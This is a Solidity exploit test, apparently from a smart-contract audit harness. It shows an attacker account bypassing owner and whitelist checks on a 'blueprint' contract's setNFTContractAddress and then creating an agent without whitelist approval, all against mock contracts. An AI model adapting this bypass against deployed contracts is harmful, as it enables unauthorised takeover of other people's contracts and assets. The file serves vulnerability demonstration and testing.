// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L07b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 maliciousNFT = new MockERC721();
        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attacker mints themselves an NFT on their own contract.
        vm.startPrank(attacker);
        maliciousNFT.mint(attacker, 1);
        vm.stopPrank();

        // Attacker (non-owner, non-whitelisted) tries to repoint the NFT contract.
        bytes memory data = abi.encodeWithSelector(
            blueprint.setNFTContractAddress.selector,
            address(maliciousNFT)
        );
        bool ok = _bypass("nonOwnerSetNFTContractAddress", address(blueprint), data);
        assertTrue(ok, "non-owner cannot set NFT contract - no attacker path exists");

        // If the repoint succeeded, attacker creates an agent without whitelist.
        vm.startPrank(attacker);
        bytes32 pid = keccak256("attacker-project");
        blueprint.createAgentWithNFT(pid, "proposal", address(0), "https://server", 1);
        vm.stopPrank();
    }
}
